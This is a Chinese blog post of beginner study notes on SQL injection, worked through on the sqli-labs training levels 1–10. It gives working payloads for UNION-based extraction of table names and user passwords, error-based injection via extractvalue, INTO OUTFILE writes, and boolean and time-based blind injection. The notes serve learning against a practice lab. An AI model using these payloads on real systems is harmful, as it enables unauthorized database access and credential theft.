---
title: "Re0:从零开始的web学习 part.1"
description: "sql注入入门"
date: "2026-12-07 14:57:36+08:00"
draft: false
tags: ["notes"]
---

# sql注入入门
*目前的笔记基于sqli-lab 1-10而写*
## 0.sql注入原理
简单来说就是：输入被拼进 SQL，数据变成了指令
## 1.判断注入和闭合
进入一个数据库
#### 1.判断闭合
最简单的方法是输入单个 ' 查看页面变化
有报错就是存在注入
或者
```
?id=1' and 1=1 --+    页面正常
?id=1' and 1=2 --+    报错
```
即存在注入
#### 2.闭合格式
可能遇到多种闭合的格式
- 什么都不加，纯数字
- 什么都加，比如 ' " ) % 等等等等

## 2.开始注入！
通过报错等等尝试得到闭合方式后，就可以开始注入了


#### 1.联合查询注入
查询结果回显时的公式化注入
以less1举例
1. 先确定列数和回显位
```
?id=1' order by 3 --+   //正常
?id=1' order by 4 --+   //报错，说明只有3列
```
为得到回显位，不能让原本的输出结果输出出来
输入?id=-1
使用`union`进行联合查询
```
?id=-1' union select 1,2,3 --+   //页面出现 2 和 3，确定回显位
```
2. 查库查表查列查数据
根据刚才得到的列数和回显位，使用union进行联合查询
```
?id=-1' union select 1,2,database() --+    //得到库名security
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database() --+    //得到表名email...等等等等
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='刚刚查到的表名' and table_schema=database() --+    //得到列名
?id=-1' union select 1,2,password from users where id=1 --+    //得到要查的东西
```

#### 2.报错注入
联合查询注入的简单升级版，适用于查询结果不回显的情况
只需将 `union <查询语句...>` 
变成 `and extractvalue(1, concat(0x7e, (<查询语句>), 0x7e))`，让回显在报错里即可


#### 3.INTO OUTFILE
在可注入的前提下，仍然有很多限制的特殊注入，同时要达成：
- 用户拥有 FILE 权限
- secure_file_priv 变量允许写入目标路径
- MySQL 服务进程对目标目录有写入权限
以less7举例

```
?id=-1')) union select 1,查到的列1,查到的列2 from 查到的表名 into outfile '<目标目录>/out.txt' --+   //写入文件，以out.txt举例 
/out.txt    //读取刚刚写入的文件
```
#### 4.布尔盲注
查询结果和报错都不回显具体内容的情况下使用的方法，通过页面正常、异常来“猜”
```
?id=1' and 1=1 --+  
?id=1' and 1=2 --+    //用这两个语句判断闭合
?id=1' and ascii(substr((select database()),1,1)) =115 --+    //判断库名的第一个字符是不是“s”
```
逐字猜很明显效率过低，可以利用ascii码
先询问长度
```
?id=1' and length((select database()))>n --+    //用大小于判断长度区间
```

随后可以使用二分逐字母判断，每个字母最多7次判断，举个例子：
```
第一次判断 初始区间[32, 126] > 79 成立 ->[80, 126]
第二次	 [80, 126]    > 103 成立	->[104, 126]
第三次	[104, 126]	> 115	不成立	->[104, 115]
第四次	[104, 115]	> 109 成立	->[110, 115]
第五次	[110, 115]	> 112 成立	->[113, 115]
第六次	[113, 115]	> 114 成立	-> 115 -> 's'
```

~~脚本太长了就不放了~~

#### 5.时间盲注
无论成功查询还是报错，页面都永远一样
通过页面响应时间来“猜”（和布尔盲注原理差不多，没有回显创造回显）
```
id=1' and if((substr((select database()),1,1)='s'),sleep(2),1) --+    //判断库名的第一个字符是不是“s”
```
和布尔盲注相似，不多赘述



*持续更新中...*
